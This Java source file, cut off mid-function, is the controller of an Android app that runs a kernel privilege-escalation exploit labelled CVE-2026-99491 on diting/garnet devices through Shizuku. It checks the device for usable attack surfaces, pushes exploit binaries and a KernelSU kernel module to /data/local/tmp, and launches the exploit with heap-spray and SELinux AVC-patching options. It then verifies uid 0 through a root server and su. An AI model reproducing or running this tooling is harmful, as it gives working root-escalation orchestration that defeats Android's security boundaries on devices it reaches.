package com.kris.cve99491;

import android.content.Context;
import android.content.pm.PackageInfo;
import android.content.pm.PackageManager;
import android.os.Handler;
import android.os.Looper;

import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.nio.charset.StandardCharsets;
import java.text.SimpleDateFormat;
import java.util.ArrayList;
import java.util.Date;
import java.util.List;
import java.util.Locale;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;

import org.json.JSONArray;
import org.json.JSONObject;
import rikka.shizuku.Shizuku;

/**
 * Non-UI controller for the CVE-2026-99491 diting/garnet temporary-root app.
 *
 * <p>All Shizuku, exploit, asset, manager and preference logic lives here so
 * the Miuix Compose front end can present the same commands and persisted
 * settings without changing the runner contract.
 */
public final class MainController {

    public interface Listener {
        void onLogChanged(String log);
        void onStatusChanged(String status);
        void onBusyChanged(boolean busy);
        void onToast(String message);
        void onManagersChanged(List<ManagerOption> managers, int selectedIndex);
    }

    public static final class ManagerOption {
        public final String name;
        public final String displayName;
        public final String packageName;
        public final String version;
        public final boolean installed;
        public final String label;

        ManagerOption(String name, String displayName, String packageName,
                String version, boolean installed) {
            this.name = name;
            this.displayName = displayName;
            this.packageName = packageName;
            this.version = version;
            this.installed = installed;
            this.label = displayName + " (" + name + ")"
                    + (installed ? " [installed]" : " [NOT installed]");
        }
    }

    public static final class RunParams {
        public String cpu;
        public String spray;
        public String spread;
        public String patchDelay;
        public String avcMode;
        public String avcSched;
        public String avcRounds;
        public String avcTries;
        public String ksudMode;
    }

    private static final String WORK = "/data/local/tmp/cve99491app";
    private static final String PROOF_OUT = "/data/local/tmp/cve99491.out";
    private static final String PROOF_EXEC = "/data/local/tmp/cve99491.exec.out";
    private static final String PROOF_SH = "/data/local/tmp/cve99491.sh.out";
    private static final String PROOF_KSU = "/data/local/tmp/cve99491.ksu.out";
    private static final String RS_CMD = "/data/local/tmp/cve99491.cmd";
    private static final String RS_OUT = "/data/local/tmp/cve99491.cmd.out";
    private static final String RS_STATUS = "/data/local/tmp/cve99491.cmd.status";
    private static final String KO_DEV = "/data/local/tmp/ksu-a12.ko";
    private static final String SYMS_DEV = "/data/local/tmp/ko-syms-5.10.246-diting.txt";
    private static final String LIBKSUD_DEV = "/data/local/tmp/libksud.so";
    private static final int PERM_REQUEST = 99491;

    private static final String PREFLIGHT_SCRIPT =
            "echo '###id'; id; "
            + "echo '###idz'; id -Z; "
            + "echo '###enf'; getenforce; "
            + "echo '###dev'; getprop ro.product.device; "
            + "echo '###sdk'; getprop ro.build.version.sdk; "
            + "echo '###boot'; cat /proc/sys/kernel/random/boot_id; "
            + "echo '###uptime'; cut -d. -f1 /proc/uptime; "
            + "echo '###ksu'; grep -i kernelsu /proc/modules 2>/dev/null || true; "
            + "echo '###trace'; "
            + "for p in /sys/kernel/tracing /sys/kernel/debug/tracing; do "
            + "  echo \"path=$p\"; "
            + "  if [ -w \"$p/events/kmem/rss_stat/trigger\" ]; then echo 'trigger=w'; else echo 'trigger=no'; fi; "
            + "  if [ -w \"$p/tracing_on\" ]; then echo 'tracing=w'; else echo 'tracing=no'; fi; "
            + "  if [ -r \"$p/per_cpu/cpu0/trace_pipe_raw\" ]; then echo 'pipe=r'; else echo 'pipe=no'; fi; "
            + "done; "
            + "if [ -e /dev/uhid ]; then echo 'uhid=yes'; else echo 'uhid=no'; fi";

    // User-configurable run params (persisted in SharedPreferences)
    private static final String PREFS = "diting_prefs";
    private static final String K_CPU = "cpu_spec";
    private static final String K_SPRAY = "spray_n";
    private static final String K_SPREAD = "spread_ms";
    private static final String K_PATCH_DELAY = "patch_delay";
    private static final String DEF_PATCH_DELAY = "30";
    private static final String K_AVC_MODE = "avc_mode";
    private static final String DEF_AVC_MODE = "newest";
    private static final String K_AVC_ROUNDS = "avc_rounds";
    private static final String DEF_AVC_ROUNDS = "4";
    private static final String K_ATTEMPTS_LEGACY = "attempts";
    private static final String K_AVC_TRIES = "avc_tries";
    private static final String DEF_AVC_TRIES = "0";
    private static final String K_KSUD_MODE = "ksud_mode";
    private static final String DEF_KSUD_MODE = "finit_module";
    private static final String K_AVC_SCHED = "avc_sched";
    private static final String DEF_AVC_SCHED = "";
    private static final String DEF_CPU = "0-7";
    private static final String DEF_SPRAY = "16384";
    private static final String DEF_SPREAD = "1200";

    private final Context context;
    private final Listener listener;
    private final StringBuilder log = new StringBuilder();
    private final Handler main = new Handler(Looper.getMainLooper());
    private final ExecutorService worker = Executors.newSingleThreadExecutor();
    private volatile boolean busy;
    private boolean permissionRequestedThisSession;
    private String lastProofDump = "";
    private volatile String selectedManager = null;
    private List<ManagerOption> managerOptions = new ArrayList<>();

    public MainController(Context context, Listener listener) {
        this.context = context;
        this.listener = listener;
    }

    // ------------------------------------------------------------------ lifecycle

    public void start() {
        append("[*] App commit: " + BuildInfo.COMMIT);
        refreshManagers();

        Shizuku.addBinderReceivedListenerSticky(new Shizuku.OnBinderReceivedListener() {
            @Override
            public void onBinderReceived() {
                append("[*] Shizuku binder received.");
                refreshStatus();
            }
        });
        Shizuku.addBinderDeadListener(new Shizuku.OnBinderDeadListener() {
            @Override
            public void onBinderDead() {
                append("[!] Shizuku binder died (server stopped or device rebooted).");
                refreshStatus();
            }
        });
        Shizuku.addRequestPermissionResultListener(
                new Shizuku.OnRequestPermissionResultListener() {
                    @Override
                    public void onRequestPermissionResult(int requestCode, int grantResult) {
                        append("[*] Shizuku permission result: "
                                + (grantResult == PackageManager.PERMISSION_GRANTED
                                ? "GRANTED" : "DENIED"));
                        refreshStatus();
                    }
                });

        checkPreviousRun();
        refreshStatus();
    }

    public void destroy() {
        worker.shutdownNow();
    }

    private void runOnMain(Runnable r) {
        if (Looper.myLooper() == Looper.getMainLooper()) {
            r.run();
        } else {
            main.post(r);
        }
    }

    // -------------------------------------------------------------- logging

    private void append(final String line) {
        main.post(new Runnable() {
            @Override
            public void run() {
                if (log.length() > 300_000) {
                    log.delete(0, 100_000);
                }
                log.append(line).append('\n');
                if (listener != null) listener.onLogChanged(log.toString());
            }
        });
    }

    private void toast(final String s) {
        main.post(new Runnable() {
            @Override
            public void run() {
                if (listener != null) listener.onToast(s);
            }
        });
    }

    public String getLogText() {
        return log.toString();
    }

    public void clearLog() {
        runOnMain(new Runnable() {
            @Override
            public void run() {
                log.setLength(0);
                if (listener != null) listener.onLogChanged("");
            }
        });
    }

    public void runInBackground(final String label, final Runnable task) {
        if (busy) {
            toast("A task is already running");
            return;
        }
        busy = true;
        if (listener != null) listener.onBusyChanged(true);
        worker.execute(new Runnable() {
            @Override
            public void run() {
                try {
                    task.run();
                } catch (Throwable t) {
                    append("[X] " + label + " crashed: " + t);
                } finally {
                    main.post(new Runnable() {
                        @Override
                        public void run() {
                            busy = false;
                            if (listener != null) listener.onBusyChanged(false);
                            refreshStatus();
                        }
                    });
                }
            }
        });
    }

    public void startCheck() {
        runInBackground("Check", new Runnable() {
            @Override
            public void run() {
                doCheck();
            }
        });
    }

    public void startRoot(final boolean ksu) {
        runInBackground(ksu ? "ksu" : "root", new Runnable() {
            @Override
            public void run() {
                doRoot(ksu);
            }
        });
    }

    public void startQuit() {
        runInBackground("quitroot", new Runnable() {
            @Override
            public void run() {
                sendQuit();
            }
        });
    }

    // ------------------------------------------------------------- status

    private void refreshStatus() {
        StringBuilder sb = new StringBuilder();
        sb.append("package com.kris.cve99491 | target diting / garnet\n");
        boolean alive = ShizukuShell.binderAlive();
        if (!alive) {
            sb.append("Shizuku: NOT RUNNING\n");
            sb.append("Start it over ADB after every reboot:\n");
            sb.append("  adb shell <manager-apk>/lib/arm64/libshizuku.so\n");
            sb.append("(see README for the exact command)\n");
        } else {
            sb.append("Shizuku: binder OK\n");
            int perm = -1;
            try {
                perm = Shizuku.checkSelfPermission();
            } catch (Throwable t) {
                sb.append("  client not attached: ").append(t).append('\n');
                sb.append("  close and reopen this app after starting Shizuku\n");
            }
            if (perm == PackageManager.PERMISSION_GRANTED) {
                sb.append("  permission: GRANTED\n");
                try {
                    sb.append("  server uid=").append(Shizuku.getUid())
                            .append(" api=").append(Shizuku.getVersion())
                            .append(" selinux=").append(Shizuku.getSELinuxContext()).append('\n');
                } catch (Throwable t) {
                    sb.append("  server query failed: ").append(t).append('\n');
                }
            } else if (perm == PackageManager.PERMISSION_DENIED) {
                sb.append("  permission: NOT GRANTED (tap Grant Shizuku)\n");
            }
        }
        final String status = sb.toString();
        runOnMain(new Runnable() {
            @Override
            public void run() {
                if (listener != null) listener.onStatusChanged(status);
            }
        });
    }

    public void requestShizukuPermission() {
        if (!ShizukuShell.binderAlive()) {
            toast("Start Shizuku over ADB first");
            append("[!] Shizuku is not running. Start it over ADB, then reopen this app.");
            return;
        }
        try {
            permissionRequestedThisSession = true;
            Shizuku.requestPermission(PERM_REQUEST);
            append("[*] Shizuku permission request sent. Tap Allow in the Shizuku dialog.");
        } catch (Throwable t) {
            append("[X] requestPermission failed: " + t);
        }
    }

    // ------------------------------------------------------------ preflight

    private static final class Preflight {
        boolean ok;
        String reason = "";
        String raw = "";
        String bootId = "";
        String id = "";
        String idZ = "";
        String enforce = "";
        String device = "";
        long uptime = -1;
        boolean ksuLoaded;
    }

    private static final class PostState {
        boolean reachable;
        boolean bootSame;
        boolean enforcing;
        boolean ksuLoaded;
        String raw = "";
        String error = "";
    }

    private static String section(String raw, String key) {
        String marker = "###" + key;
        int i = raw.indexOf(marker);
        if (i < 0) return "";
        i = raw.indexOf('\n', i);
        if (i < 0) return "";
        int j = raw.indexOf("\n###", i + 1);
        String s = (j < 0) ? raw.substring(i + 1) : raw.substring(i + 1, j);
        return s.trim();
    }

    private static String firstLine(String s) {
        int i = s.indexOf('\n');
        return (i < 0 ? s : s.substring(0, i)).trim();
    }

    private Preflight preflight(boolean forKsu) {
        Preflight pf = new Preflight();

        if (!ShizukuShell.binderAlive()) {
            pf.reason = "Shizuku server is not running.";
            return pf;
        }

        int perm;
        try {
            perm = Shizuku.checkSelfPermission();
        } catch (Throwable t) {
            pf.reason = "Shizuku client is not attached (" + t
                    + "). Start Shizuku over ADB, then close and reopen this app.";
            return pf;
        }
        if (perm != PackageManager.PERMISSION_GRANTED) {
            pf.reason = "Shizuku permission is not granted.";
            return pf;
        }

        int serverUid;
        try {
            serverUid = Shizuku.getUid();
        } catch (Throwable t) {
            pf.reason = "Cannot query the Shizuku server: " + t;
            return pf;
        }
        if (serverUid != 2000) {
            pf.reason = "Shizuku server runs as uid " + serverUid
                    + ", expected 2000 (ADB shell). Restart Shizuku over ADB,"
                    + " not with root.";
            return pf;
        }

        ShizukuShell.Result r = ShizukuShell.sh(PREFLIGHT_SCRIPT, 25000, null);
        pf.raw = r.stdout;
        if (r.channelDead) {
            pf.reason = "Shell channel died during preflight: " + r.error;
            return pf;
        }
        if (r.timedOut) {
            pf.reason = "Preflight command timed out.";
            return pf;
        }

        pf.id = firstLine(section(pf.raw, "id"));
        pf.idZ = firstLine(section(pf.raw, "idz"));
        pf.enforce = firstLine(section(pf.raw, "enf"));
        pf.device = firstLine(section(pf.raw, "dev"));
        pf.bootId = firstLine(section(pf.raw, "boot"));
        String up = firstLine(section(pf.raw, "uptime"));
        try {
            pf.uptime = Long.parseLong(up.trim());
        } catch (NumberFormatException ignored) {
        }
        String ksu = section(pf.raw, "ksu").toLowerCase(Locale.US);
        pf.ksuLoaded = ksu.contains("kernelsu");

        boolean triggerW = false, tracingW = false, pipeR = false, uhid = false;
        String trace = section(pf.raw, "trace").toLowerCase(Locale.US);
        String[] traceLines = trace.split("\n");
        boolean pathTrigger = false, pathTracing = false, pathPipe = false;
        for (String rawLine : traceLines) {
            String line = rawLine.trim();
            if (line.startsWith("path=")) {
                if (pathTrigger && pathTracing && pathPipe) {
                    triggerW = true;
                    tracingW = true;
                    pipeR = true;
                }
                pathTrigger = pathTracing = pathPipe = false;
            } else if (line.equals("trigger=w")) {
                pathTrigger = true;
            } else if (line.equals("tracing=w")) {
                pathTracing = true;
            } else if (line.equals("pipe=r")) {
                pathPipe = true;
            } else if (line.equals("uhid=yes")) {
                uhid = true;
            }
        }
        if (pathTrigger && pathTracing && pathPipe) {
            triggerW = tracingW = pipeR = true;
        }

        List<String> problems = new ArrayList<>();
        if (!pf.id.contains("uid=2000(shell)")) {
            problems.add("shell is not uid 2000 (" + pf.id + ")");
        }
        if (!pf.idZ.contains("u:r:shell:s0")) {
            problems.add("SELinux domain is not u:r:shell:s0 (" + pf.idZ + ")");
        }
        if (!"Enforcing".equals(pf.enforce)) {
            problems.add("SELinux is '" + pf.enforce + "', not Enforcing");
        }
        if (!"diting".equals(pf.device) && !"garnet".equals(pf.device)) {
            problems.add("ro.product.device='" + pf.device + "', not diting or garnet");
        }
        if (pf.uptime < 60) {
            problems.add("uptime is " + pf.uptime + "s, need >= 60s after boot");
        }
        if (pf.bootId.isEmpty()) {
            problems.add("cannot read boot_id");
        }
        if (!(triggerW && tracingW && pipeR)) {
            problems.add("tracefs rss_stat trigger / tracing_on / trace_pipe_raw not usable");
        }
        if (!uhid) {
            problems.add("/dev/uhid missing");
        }
        if (forKsu && pf.ksuLoaded) {
            problems.add("KernelSU is already loaded (/proc/modules); reboot first");
        }

        pf.ok = problems.isEmpty();
        pf.reason = pf.ok ? "" : join(problems, "; ");
        return pf;
    }

    private static String join(List<String> items, String sep) {
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < items.size(); i++) {
            if (i > 0) sb.append(sep);
            sb.append(items.get(i));
        }
        return sb.toString();
    }

    private void doCheck() {
        append("========== Check ==========");
        if (!ShizukuShell.binderAlive()) {
            append("[X] Shizuku is not running. Start it over ADB, then reopen the app.");
            return;
        }
        int perm;
        try {
            perm = Shizuku.checkSelfPermission();
        } catch (Throwable t) {
            append("[X] Shizuku client not attached: " + t);
            append("    Start Shizuku over ADB, then close and reopen this app.");
            return;
        }
        if (perm != PackageManager.PERMISSION_GRANTED) {
            append("[!] Shizuku permission not granted.");
            if (!permissionRequestedThisSession) {
                main.post(new Runnable() {
                    @Override
                    public void run() {
                        requestShizukuPermission();
                    }
                });
            } else {
                append("    Tap 'Grant Shizuku' and Allow the request.");
            }
            return;
        }

        try {
            append("Shizuku uid=" + Shizuku.getUid()
                    + " api=" + Shizuku.getVersion()
                    + " selinux=" + Shizuku.getSELinuxContext());
        } catch (Throwable t) {
            append("[X] Shizuku query failed: " + t);
            return;
        }

        Preflight pf = preflight(false);
        append("raw device report:");
        for (String line : pf.raw.split("\n")) {
            if (!line.trim().isEmpty()) append("  " + line);
        }
        if (pf.ok) {
            append("[+] Preflight PASS: diting or garnet, Enforcing, shell domain, uid 2000,"
                    + " uptime " + pf.uptime + "s, tracefs/uhid usable.");
        } else {
            append("[-] Preflight FAIL: " + pf.reason);
            append("[!] Reboot to a clean, settled boot before attempting the exploit.");
        }
    }

    // --------------------------------------------------------------- root flows

    private String getPref(String k, String def) {
        return context.getSharedPreferences(PREFS, Context.MODE_PRIVATE).getString(k, def);
    }

    private void setPref(String k, String v) {
        context.getSharedPreferences(PREFS, Context.MODE_PRIVATE).edit().putString(k, v).apply();
    }

    public RunParams loadRunParams() {
        RunParams p = new RunParams();
        p.cpu = getPref(K_CPU, DEF_CPU);
        p.spray = getPref(K_SPRAY, DEF_SPRAY);
        p.spread = getPref(K_SPREAD, DEF_SPREAD);
        p.patchDelay = getPref(K_PATCH_DELAY, DEF_PATCH_DELAY);
        p.avcMode = getPref(K_AVC_MODE, DEF_AVC_MODE);
        p.avcSched = getPref(K_AVC_SCHED, DEF_AVC_SCHED);
        p.avcRounds = getPref(K_AVC_ROUNDS,
                getPref(K_ATTEMPTS_LEGACY, DEF_AVC_ROUNDS));
        p.avcTries = getPref(K_AVC_TRIES, DEF_AVC_TRIES);
        p.ksudMode = getPref(K_KSUD_MODE, DEF_KSUD_MODE);
        return p;
    }

    /** Validate and persist the same keys the old Run params dialog saved. */
    public String saveRunParams(RunParams p) {
        if (p == null) return "Invalid run params.";
        String err = validateRunParams(p.cpu, p.spray, p.spread, p.patchDelay,
                p.avcMode, p.avcSched, p.avcRounds, p.avcTries, p.ksudMode);
        if (err != null) return err;
        setPref(K_CPU, p.cpu);
        setPref(K_SPRAY, p.spray);
        setPref(K_SPREAD, p.spread);
        setPref(K_PATCH_DELAY, p.patchDelay);
        setPref(K_AVC_MODE, p.avcMode);
        setPref(K_AVC_SCHED, p.avcSched);
        setPref(K_ATTEMPTS_LEGACY, p.avcRounds);
        setPref(K_AVC_ROUNDS, p.avcRounds);
        setPref(K_AVC_TRIES, p.avcTries);
        setPref(K_KSUD_MODE, p.ksudMode);
        return null;
    }

    private static boolean isNumericInRange(String s, long min, long max) {
        if (s == null) return false;
        String t = s.trim();
        if (t.isEmpty() || !t.matches("[0-9]+")) return false;
        try {
            long v = Long.parseLong(t);
            return v >= min && v <= max;
        } catch (NumberFormatException e) {
            return false;
        }
    }

    private static boolean validCpuSpec(String s) {
        if (s == null) return false;
        String t = s.trim();
        if (t.isEmpty() || t.length() > 64) return false;
        String[] parts = t.split(",", -1);
        int mask = 0;
        for (String p : parts) {
            if (p.isEmpty()) return false;
            int dash = p.indexOf('-');
            try {
                if (dash >= 0) {
                    if (p.indexOf('-', dash + 1) >= 0) return false;
                    String sa = p.substring(0, dash);
                    String sb = p.substring(dash + 1);
                    if (!sa.matches("[0-9]+") || !sb.matches("[0-9]+")) return false;
                    int a = Integer.parseInt(sa);
                    int b = Integer.parseInt(sb);
                    if (a < 0 || b > 7 || a > b) return false;
                    for (int c = a; c <= b; c++) mask |= 1 << c;
                } else {
                    if (!p.matches("[0-9]+")) return false;
                    int a = Integer.parseInt(p);
                    if (a < 0 || a > 7) return false;
                    mask |= 1 << a;
                }
            } catch (NumberFormatException e) {
                return false;
            }
        }
        return mask != 0;
    }

    private static boolean validAvcMode(String s) {
        return "newest".equals(s) || "allcand".equals(s)
                || "percan".equals(s) || "classic".equals(s);
    }

    private static boolean validKsudMode(String s) {
        return "finit_module".equals(s) || "late-load".equals(s);
    }

    private static boolean validAvcSchedule(String s) {
        if (s == null) return false;
        if (s.isEmpty()) return true;
        int total = 0;
        String[] parts = s.split(",", -1);
        for (String p : parts) {
            String[] toks = p.split(":", -1);
            if (toks.length < 2 || toks.length > 3) return false;
            if (!validAvcMode(toks[0])) return false;
            if (!isNumericInRange(toks[1], 1, 16)) return false;
            if (toks.length == 3 && !isNumericInRange(toks[2], 0, 500)) return false;
            total += Integer.parseInt(toks[1].trim());
            if (total > 16) return false;
        }
        return total > 0;
    }

    private static boolean validPkgName(String s) {
        return s != null && s.matches("[A-Za-z][A-Za-z0-9_]*(\\.[A-Za-z][A-Za-z0-9_]*)+");
    }

    private static String validateRunParams(String cpu, String spray, String spread,
            String delay, String avcMode, String sched, String avcRounds,
            String avcTries, String ksudMode) {
        if (!validCpuSpec(cpu)) return "CPU spec must look like 0, 0-7, 4-7 or 0,2 (CPUs 0-7).";
        if (!isNumericInRange(spray, 1, 65536)) return "Spray count must be 1..65536.";
        if (!isNumericInRange(spread, 1, 60000)) return "Spread ms must be 1..60000.";
        if (!isNumericInRange(delay, 0, 500)) return "Patch delay must be 0..500 ms.";
        if (!validAvcMode(avcMode)) return "Invalid AVC mode.";
        if (!validAvcSchedule(sched)) {
            return "Invalid AVC hybrid schedule (rounds 1..16, delay 0..500, max 16 total rounds).";
        }
        if (!isNumericInRange(avcRounds, 1, 16)) return "AVC rounds must be 1..16.";
        if (!isNumericInRange(avcTries, 0, 16))
            return "AVC tries must be 0 (auto) or 1..16.";
        if (!validKsudMode(ksudMode)) return "Invalid ksud mode.";
        return null;
    }

    private void doRoot(boolean ksu) {
        append("========== " + (ksu ? "Root + KernelSU" : "Root (non-KSU)") + " ==========");
        lastProofDump = "";
        writeMarker("STARTED " + now() + " mode=" + (ksu ? "ksu" : "exp"));

        String spray = getPref(K_SPRAY, DEF_SPRAY).trim();
        String spread = getPref(K_SPREAD, DEF_SPREAD).trim();
        String cpu = getPref(K_CPU, DEF_CPU).trim();
        String delay = getPref(K_PATCH_DELAY, DEF_PATCH_DELAY).trim();
        String avcMode = getPref(K_AVC_MODE, DEF_AVC_MODE).trim();
        String sched = getPref(K_AVC_SCHED, DEF_AVC_SCHED).trim();
        String avcRounds = getPref(K_AVC_ROUNDS,
                getPref(K_ATTEMPTS_LEGACY, DEF_AVC_ROUNDS)).trim();
        String avcTries = getPref(K_AVC_TRIES, DEF_AVC_TRIES).trim();
        String ksudMode = getPref(K_KSUD_MODE, DEF_KSUD_MODE).trim();
        String paramErr = validateRunParams(cpu, spray, spread, delay,
                avcMode, sched, avcRounds, avcTries, ksudMode);
        if (paramErr != null) {
            append("[-] Invalid stored run params: " + paramErr);
            append("[!] Open a root button and re-enter valid Run params.");
            writeMarker("DONE invalid-params " + now());
            return;
        }

        Preflight pf = preflight(ksu);
        if (!pf.ok) {
            append("[-] Preflight FAIL: " + pf.reason);
            append("[!] Aborting without touching the kernel. Reboot to a clean,"
                    + " settled boot before trying again.");
            writeMarker("DONE aborted-preflight " + now());
            return;
        }
        append("[+] Preflight PASS: boot=" + pf.bootId + " uptime=" + pf.uptime
                + "s selinux=" + pf.enforce);
        append("[*] shell: " + pf.id);
        append("[*] domain: " + pf.idZ);

        try {
            ensureChannelFiles();

            if (ksu) {
                ShizukuShell.pushAsset(context.getAssets(), "exp-ksu", WORK + "/exp-ksu", 0755,
                        this::append);
                ShizukuShell.pushAsset(context.getAssets(), "managers/" + managerDirName() + "/kernelsu.ko", KO_DEV, 0644, this::append);
                ShizukuShell.pushAsset(context.getAssets(), "ko-syms-5.10.246-diting.txt",
                        SYMS_DEV, 0644, this::append);
                MgrInfo mi = selectedManagerInfo();
                if (mi == null || mi.packageName == null)
                    throw new java.io.IOException("no selected manager info");
                if (!isPkgInstalled(mi.packageName))
                    throw new java.io.IOException(mi.packageName + " not installed");
                if (!validPkgName(mi.packageName))
                    throw new java.io.IOException("invalid manager package name: "
                            + mi.packageName);
                // Pass the selected manager package to ksu_boot.c through
                // the shell user (untrusted_app cannot write /data/local/tmp).
                ShizukuShell.pushBytes((mi.packageName + "\n").getBytes(StandardCharsets.UTF_8),
                        "/data/local/tmp/ksu-pkg.txt", 0644, this::append);
                extractLibksud(mi.packageName);
            } else {
                ShizukuShell.pushAsset(context.getAssets(), "exp", WORK + "/exp", 0755,
                        this::append);
            }

            // Pass argv directly (no sh -c) so stored UI values cannot be
            // interpreted as shell syntax.
            java.util.ArrayList<String> argv = new java.util.ArrayList<>();
            argv.add(ksu ? WORK + "/exp-ksu" : WORK + "/exp");
            argv.add("--spread");
            argv.add(spray);
            argv.add(spread);
            argv.add("--cpu");
            argv.add(cpu);
            argv.add("--patch-delay");
            argv.add(delay);
            argv.add("--avc-mode");
            argv.add(avcMode);
            if (!sched.isEmpty()) {
                argv.add("--avc-schedule");
                argv.add(sched);
            }
            argv.add("--avc-rounds");
            argv.add(avcRounds);
            argv.add("--avc-tries");
            argv.add(avcTries);
            argv.add("--ksud-mode");
            argv.add(ksudMode);
            if (ksu) {
                argv.add("--syms");
                argv.add(SYMS_DEV);
            }
            String[] cmdArgv = argv.toArray(new String[0]);
            append("[*] exec: " + join(java.util.Arrays.asList(cmdArgv), " "));
            append("[!] If the device reboots or this log stops now, the run FAILED.");
            long timeout = ksu ? 330000L : 270000L;
            ShizukuShell.Result r = ShizukuShell.exec(
                    cmdArgv, WORK, null, timeout, this::append);

            if (r.channelDead) {
                saveLastOutput(r.all());
                append("[X] Shizuku channel died while exp was running: " + r.error);
                append("[X] Device likely rebooted/panicked. This run FAILED;"
                        + " do not retry without a clean boot.");
                writeMarker("DONE channel-dead " + now());
                return;
            }
            if (r.timedOut) {
                saveLastOutput(r.all());
                append("[X] exp did not finish within " + (timeout / 1000)
                        + "s (destroyed). Treat as FAILED; reboot before retrying.");
                writeMarker("DONE timeout " + now());
                return;
            }
            append("[*] exp exit code=" + r.code);

            PostState post = checkPostState(pf.bootId);
            dumpProofs();

            if (!post.reachable) {
                saveLastOutput(lastProofDump);
                append("[X] Cannot reach the shell after the run"
                        + (post.error.isEmpty() ? "" : " (" + post.error + ")")
                        + ". This run FAILED; reboot and verify a clean boot.");
                writeMarker("DONE unreachable " + now());
                return;
            }
            if (!post.bootSame) {
                saveLastOutput(lastProofDump);
                append("[X] boot_id changed or uptime went backwards: the device"
                        + " rebooted during the run. FAILED.");
                writeMarker("DONE rebooted " + now());
                return;
            }
            append("[*] post_enforce=" + (post.enforcing ? "Enforcing" : "NOT Enforcing"));

            boolean proofRoot;
            if (ksu) {
                proofRoot = doKsuProof();
            } else {
                proofRoot = doRootcmdProof();
            }

            if (!post.enforcing) {
                append("[!] SELinux is not Enforcing after the run. REBOOT NOW"
                        + " before any retry; a permissive leftover breaks the"
                        + " setenforce check.");
            }
            if (proofRoot && post.enforcing) {
                append("[+] SUCCESS: uid 0 proof obtained and SELinux is Enforcing.");
                append("[*] Root is memory-only and will disappear on reboot.");
                if (ksu) {
                    String pkg = managerPackage();
                    append("[*] KernelSU manager package: "
                            + (managerInstalled() ? pkg + " installed"
                            : pkg + " NOT installed"));
                }
                writeMarker("DONE success " + now());
            } else {
                append("[X] FAILED: no valid uid 0 proof"
                        + (post.enforcing ? "" : " (and SELinux is not Enforcing)") + ".");
                append("[!] Do not retry on this boot. Reboot, wait for"
                        + " boot_completed=1 and >= 60 s uptime, then try once.");
                saveLastOutput(lastProofDump);
                writeMarker("DONE failed " + now());
            }
        } catch (Throwable t) {
            saveLastOutput(lastProofDump);
            append("[X] Run failed with exception: " + t);
            append("[!] If the exception mentions a dead binder/process, the device"
                    + " likely rebooted. Reboot and retry once from a clean boot.");
            writeMarker("DONE exception " + now());
        }
    }

    private void ensureChannelFiles() throws Exception {
        String script = "mkdir -p " + WORK + "; "
                + "rm -f " + RS_CMD + " " + RS_OUT + " " + RS_STATUS
                + " /data/local/tmp/cve99491.srv.log; "
                + "touch " + RS_CMD + " " + RS_OUT + " " + RS_STATUS
                + " /data/local/tmp/cve99491.srv.log; "
                + "chmod 666 " + RS_CMD + " " + RS_OUT + " " + RS_STATUS
                + " /data/local/tmp/cve99491.srv.log";
        ShizukuShell.Result r = ShizukuShell.sh(script, 20000, null);
        if (r.channelDead || r.timedOut || r.code != 0) {
            throw new IllegalStateException("cannot prepare rootserver channel files: "
                    + r.code + " " + r.error + " " + r.stderr);
        }
        append("[*] rootserver channel files pre-created (0666, shell-owned).");
    }

    private PostState checkPostState(String bootBefore) {
        PostState ps = new PostState();
        ShizukuShell.Result r = ShizukuShell.sh(
                "echo '###boot'; cat /proc/sys/kernel/random/boot_id; "
                        + "echo '###up'; cut -d. -f1 /proc/uptime; "
                        + "echo '###enf'; getenforce; "
                        + "echo '###mod'; grep -i kernelsu /proc/modules 2>/dev/null || true",
                20000, null);
        ps.raw = r.stdout;
        if (r.channelDead || r.timedOut || r.code != 0) {
            ps.reachable = false;
            ps.error = "channelDead=" + r.channelDead + " timedOut=" + r.timedOut
                    + " code=" + r.code + " error=" + r.error
                    + " stderr=" + r.stderr.trim();
            append("[X] post-state query failed: " + ps.error);
            return ps;
        }
        ps.reachable = true;
        String boot = firstLine(section(ps.raw, "boot"));
        String enf = firstLine(section(ps.raw, "enf"));
        ps.enforcing = "Enforcing".equals(enf);
        ps.ksuLoaded = section(ps.raw, "mod").toLowerCase(Locale.US).contains("kernelsu");
        ps.bootSame = !boot.isEmpty() && boot.equals(bootBefore);
        append("[*] post boot=" + boot + " (before=" + bootBefore + ")"
                + " ksu_loaded=" + ps.ksuLoaded);
        return ps;
    }

    private void dumpProofs() {
        try {
            ShizukuShell.Result r = ShizukuShell.sh(
                    "for f in " + PROOF_OUT + " " + PROOF_EXEC + " " + PROOF_SH + " "
                            + PROOF_KSU + "; do "
                            + "echo \"###file $f\"; cat \"$f\" 2>/dev/null || echo '(missing)'; done; "
                            + "echo '###srvlog'; tail -n 40 /data/local/tmp/cve99491.srv.log 2>/dev/null || true",
                    30000, null);
            if (r.channelDead || r.timedOut || r.code != 0) {
                append("[!] proof dump command issue: channelDead=" + r.channelDead
                        + " timedOut=" + r.timedOut + " code=" + r.code
                        + " error=" + r.error + " stderr=" + r.stderr.trim());
            }
            lastProofDump = r.stdout;
            append("---- proof files ----");
            for (String line : r.stdout.split("\n")) {
                append("  " + line);
            }
        } catch (Throwable t) {
            append("[X] could not read proof files: " + t);
        }
    }

    private boolean doRootcmdProof() {
        if (!lastProofDump.contains("ROOTSERVER")) {
            append("[-] No ROOTSERVER proof; the rootserver did not come up."
                    + " Skipping rootcmd proof.");
            return false;
        }
        String id = runRootCommand("/system/bin/id");
        String enf = runRootCommand("/system/bin/getenforce");
        boolean root = firstLine(id).contains("uid=0(root)");
        boolean enforcing = false;
        for (String line : enf.split("\n")) {
            if (line.trim().equals("Enforcing")) { enforcing = true; break; }
        }
        if (root && enforcing) {
            append("[+] rootcmd proof: uid 0 in shell domain, SELinux Enforcing.");
        } else {
            append("[-] rootcmd proof incomplete: id0=" + root
                    + " enforcing=" + enforcing);
        }
        return root && enforcing;
    }

    private boolean doKsuProof() {
        String suId = "su -c '/system/bin/id -u' 2>&1 "
                + "|| PATH=/data/adb/ksu/bin:$PATH su -c '/system/bin/id -u' 2>&1 "
                + "|| /data/adb/ksu/bin/su -c '/system/bin/id -u' 2>&1";
        String suEnf = "su -c '/system/bin/getenforce' 2>&1 "
                + "|| PATH=/data/adb/ksu/bin:$PATH su -c '/system/bin/getenforce' 2>&1 "
                + "|| /data/adb/ksu/bin/su -c '/system/bin/getenforce' 2>&1";
        ShizukuShell.Result r = ShizukuShell.sh(
                "echo '###mod'; grep -i kernelsu /proc/modules 2>/dev/null || echo none; "
